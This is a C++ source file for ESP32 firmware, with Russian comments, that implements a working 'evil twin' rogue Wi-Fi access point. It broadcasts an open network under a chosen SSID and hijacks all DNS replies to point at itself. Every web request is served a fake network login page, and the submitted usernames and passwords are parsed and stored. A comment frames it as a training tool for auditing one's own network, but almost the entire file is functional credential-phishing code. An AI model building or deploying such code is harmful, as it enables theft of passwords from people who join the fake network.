#include "EvilTwin.hpp"

#include <esp_wifi.h>
#include <esp_wifi_default.h>
#include <esp_netif.h>
#include <esp_log.h>
#include <esp_http_server.h>

#include <freertos/FreeRTOS.h>
#include <freertos/task.h>

#include "lwip/sockets.h"

#include <cstring>
#include <cstdio>

namespace
{
    constexpr const char* kTag = "eviltwin";

    // Адрес нашего шлюза (SoftAP по умолчанию 192.168.4.1). DNS-перехват и
    // портал используют именно его.
    const uint8_t kApIp[4] = { 192, 168, 4, 1 };

    // Страница портала. Нейтральная (не выдаёт себя за конкретный бренд):
    // учебный rogue-AP для аудита собственной сети.
    const char* kPortalHtml =
        "<!DOCTYPE html><html lang=\"ru\"><head><meta charset=\"utf-8\">"
        "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
        "<title>Wi-Fi</title><style>"
        "body{font-family:-apple-system,Segoe UI,Roboto,sans-serif;background:#0f1419;"
        "color:#e6edf3;margin:0;display:flex;min-height:100vh;align-items:center;justify-content:center}"
        ".card{background:#161b22;border:1px solid #223;border-radius:14px;padding:28px 26px;max-width:340px;width:86%}"
        "h2{margin:0 0 6px;font-size:20px}p{margin:0 0 18px;color:#8b98a5;font-size:14px}"
        "input{width:100%;box-sizing:border-box;margin:7px 0;padding:12px;border-radius:9px;"
        "border:1px solid #30363d;background:#0d1117;color:#e6edf3;font-size:15px}"
        "button{width:100%;margin-top:12px;padding:12px;border:0;border-radius:9px;"
        "background:#2f81f7;color:#fff;font-size:15px;font-weight:600}</style></head><body>"
        "<form class=\"card\" method=\"POST\" action=\"/login\">"
        "<h2>Подключение к сети</h2>"
        "<p>Для доступа к интернету подтвердите данные вашей сети.</p>"
        "<input name=\"user\" placeholder=\"Логин / e-mail\" autocomplete=\"username\">"
        "<input name=\"pass\" type=\"password\" placeholder=\"Пароль\" autocomplete=\"current-password\">"
        "<button type=\"submit\">Подключиться</button></form></body></html>";

    const char* kThanksHtml =
        "<!DOCTYPE html><html lang=\"ru\"><head><meta charset=\"utf-8\">"
        "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
        "<title>Wi-Fi</title><style>body{font-family:sans-serif;background:#0f1419;color:#e6edf3;"
        "display:flex;min-height:100vh;align-items:center;justify-content:center;text-align:center;padding:20px}"
        "</style></head><body><div><h2>Подключение...</h2>"
        "<p style=\"color:#8b98a5\">Проверяем данные, подождите.</p></div></body></html>";

    int HexVal(char c)
    {
        if (c >= '0' && c <= '9') return c - '0';
        if (c >= 'a' && c <= 'f') return c - 'a' + 10;
        if (c >= 'A' && c <= 'F') return c - 'A' + 10;
        return -1;
    }

    std::string UrlDecode(const std::string& s)
    {
        std::string out;
        out.reserve(s.size());
        for (size_t i = 0; i < s.size(); ++i)
        {
            if (s[i] == '+') out += ' ';
            else if (s[i] == '%' && i + 2 < s.size())
            {
                int h = HexVal(s[i + 1]), l = HexVal(s[i + 2]);
                if (h >= 0 && l >= 0) { out += static_cast<char>((h << 4) | l); i += 2; }
                else out += s[i];
            }
            else out += s[i];
        }
        return out;
    }

    // Достаёт значение одного из полей (по набору возможных имён) из тела
    // application/x-www-form-urlencoded.
    std::string FieldAny(const std::string& body, const char* const* names, size_t count)
    {
        for (size_t n = 0; n < count; ++n)
        {
            std::string key = names[n];
            size_t pos = 0;
            while ((pos = body.find(key + "=", pos)) != std::string::npos)
            {
                // Убедимся, что это начало пары (начало строки или после '&').
                if (pos == 0 || body[pos - 1] == '&')
                {
                    size_t vs = pos + key.size() + 1;
                    size_t ve = body.find('&', vs);
                    if (ve == std::string::npos) ve = body.size();
                    return UrlDecode(body.substr(vs, ve - vs));
                }
                pos += key.size() + 1;
            }
        }
        return std::string();
    }

    esp_err_t PortalGetHandler(httpd_req_t* req)
    {
        httpd_resp_set_type(req, "text/html");
        httpd_resp_set_hdr(req, "Cache-Control", "no-store");
        httpd_resp_send(req, kPortalHtml, HTTPD_RESP_USE_STRLEN);
        return ESP_OK;
    }

    esp_err_t PortalPostHandler(httpd_req_t* req)
    {
        int total = req->content_len;
        if (total > 500) total = 500;
        char buf[512];
        int off = 0;
        while (off < total)
        {
            int r = httpd_req_recv(req, buf + off, total - off);
            if (r <= 0)
            {
                if (r == HTTPD_SOCK_ERR_TIMEOUT) continue;
                return ESP_FAIL;
            }
            off += r;
        }
        buf[off] = '\0';
        std::string body(buf, off);

        static const char* userNames[] = { "user", "username", "login", "email", "mail" };
        static const char* passNames[] = { "pass", "password", "pwd", "pass1", "psw" };

        PortalCred cred;
        cred.user = FieldAny(body, userNames, sizeof(userNames) / sizeof(userNames[0]));
        cred.pass = FieldAny(body, passNames, sizeof(passNames) / sizeof(passNames[0]));
        cred.raw = body;
        EvilTwin::GetInstance().AddCred(cred);

        httpd_resp_set_type(req, "text/html");
        httpd_resp_send(req, kThanksHtml, HTTPD_RESP_USE_STRLEN);
        return ESP_OK;
    }
}

EvilTwin& EvilTwin::GetInstance()
{
    static EvilTwin instance;
    return instance;
}

void EvilTwin::EnsureNetif()
{
    if (netifReady_) return;
    esp_netif_create_default_wifi_ap();
    netifReady_ = true;
}

void EvilTwin::StartHttp()
{
    if (httpHandle_) return;

    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.server_port = 80;
    config.lru_purge_enable = true;
    config.uri_match_fn = httpd_uri_match_wildcard;
    config.max_uri_handlers = 8;
    config.stack_size = 6144;

    httpd_handle_t server = nullptr;
    if (httpd_start(&server, &config) != ESP_OK)
    {
        ESP_LOGE(kTag, "httpd start failed");
        httpHandle_ = nullptr;
        return;
    }

    httpd_uri_t post = {};
    post.uri = "/login";
    post.method = HTTP_POST;
    post.handler = PortalPostHandler;
    httpd_register_uri_handler(server, &post);

    // Всё остальное (любой GET, детект captive-портала) -> страница входа.
    httpd_uri_t get = {};
    get.uri = "/*";
    get.method = HTTP_GET;
    get.handler = PortalGetHandler;
    httpd_register_uri_handler(server, &get);

    httpHandle_ = server;
}

void EvilTwin::StopHttp()
{
    if (httpHandle_)
    {
        httpd_stop(static_cast<httpd_handle_t>(httpHandle_));
        httpHandle_ = nullptr;
    }
}

void EvilTwin::DnsTask(void* arg)
{
    auto* self = static_cast<EvilTwin*>(arg);

    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0)
    {
        self->dnsTaskHandle_ = nullptr;
        vTaskDelete(nullptr);
        return;
    }

    struct sockaddr_in local;
    memset(&local, 0, sizeof(local));
    local.sin_family = AF_INET;
    local.sin_port = lwip_htons(53);
    local.sin_addr.s_addr = INADDR_ANY;
    bind(sock, reinterpret_cast<struct sockaddr*>(&local), sizeof(local));

    // Короткий таймаут приёма, чтобы задача регулярно проверяла флаг остановки.
    struct timeval tv = { 0, 300 * 1000 };
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    uint8_t buf[512];
    while (self->dnsRun_.load())
    {
        struct sockaddr_in from;
        socklen_t fromLen = sizeof(from);
        int n = recvfrom(sock, buf, sizeof(buf), 0,
                         reinterpret_cast<struct sockaddr*>(&from), &fromLen);
        if (n < static_cast<int>(sizeof(uint16_t) * 6)) continue; // не DNS-запрос

        // Превращаем запрос в ответ: QR=1, RA=1, ANCOUNT=1; вопрос оставляем как есть.
        buf[2] |= 0x80; // QR response
        buf[3] |= 0x80; // RA
        buf[6] = 0x00; buf[7] = 0x01; // ANCOUNT = 1

        int len = n;
        if (len + 16 <= static_cast<int>(sizeof(buf)))
        {
            uint8_t ans[16] = {
                0xC0, 0x0C,             // указатель на имя в вопросе (offset 12)
                0x00, 0x01,             // TYPE A
                0x00, 0x01,             // CLASS IN
                0x00, 0x00, 0x00, 0x3C, // TTL 60
                0x00, 0x04,             // RDLENGTH 4
                kApIp[0], kApIp[1], kApIp[2], kApIp[3]
            };
            memcpy(buf + len, ans, sizeof(ans));
            len += sizeof(ans);
            sendto(sock, buf, len, 0,
                   reinterpret_cast<struct sockaddr*>(&from), fromLen);
        }
    }

    close(sock);
    self->dnsTaskHandle_ = nullptr;
    vTaskDelete(nullptr);
}

void EvilTwin::Start(const std::string& ssid, uint8_t channel)
{
    if (channel < 1 || channel > 13) channel = 1;
    channel_ = channel;

    Stop(); // на случай повторного старта

    EnsureNetif();

    {
        std::lock_guard<std::mutex> lk(mtx_);
        ssid_ = ssid;
        creds_.clear();
    }

    wifi_config_t wc = {};
    size_t sl = ssid.size();
    if (sl > 32) sl = 32;
    memcpy(wc.ap.ssid, ssid.c_str(), sl);
    wc.ap.ssid_len = static_cast<uint8_t>(sl);
    wc.ap.channel = channel;
    wc.ap.authmode = WIFI_AUTH_OPEN;
    wc.ap.max_connection = 4;
    wc.ap.beacon_interval = 100;

    esp_wifi_set_mode(WIFI_MODE_AP);
    esp_wifi_set_config(WIFI_IF_AP, &wc);

    StartHttp();

    dnsRun_.store(true);
    TaskHandle_t h = nullptr;
    xTaskCreate(DnsTask, "eviltwin_dns", 4096, this, 4, &h);
    dnsTaskHandle_ = h;

    active_.store(true);
    ESP_LOGI(kTag, "evil twin up: %s ch%d", ssid.c_str(), channel);
}

void EvilTwin::Stop()
{
    active_.store(false);

    StopHttp();

    dnsRun_.store(false);
    for (int i = 0; i < 40 && dnsTaskHandle_ != nullptr; ++i)
        vTaskDelay(pdMS_TO_TICKS(20));

    esp_wifi_set_mode(WIFI_MODE_STA);
}

std::string EvilTwin::GetSsid() const
{
    std::lock_guard<std::mutex> lk(mtx_);
    return ssid_;
}

int EvilTwin::GetClientCount() const
{
    if (!active_.load()) return 0; // в STA-режиме AP-список не спрашиваем
    wifi_sta_list_t list;
    if (esp_wifi_ap_get_sta_list(&list) == ESP_OK)
        return list.num;
    return 0;
}

std::vector<PortalCred> EvilTwin::GetCreds() const
{
    std::lock_guard<std::mutex> lk(mtx_);
    return creds_;
}

size_t EvilTwin::GetCredCount() const
{
    std::lock_guard<std::mutex> lk(mtx_);
    return creds_.size();
}

void EvilTwin::AddCred(const PortalCred& c)
{
    std::lock_guard<std::mutex> lk(mtx_);
    if (creds_.size() < 64) creds_.push_back(c);
}
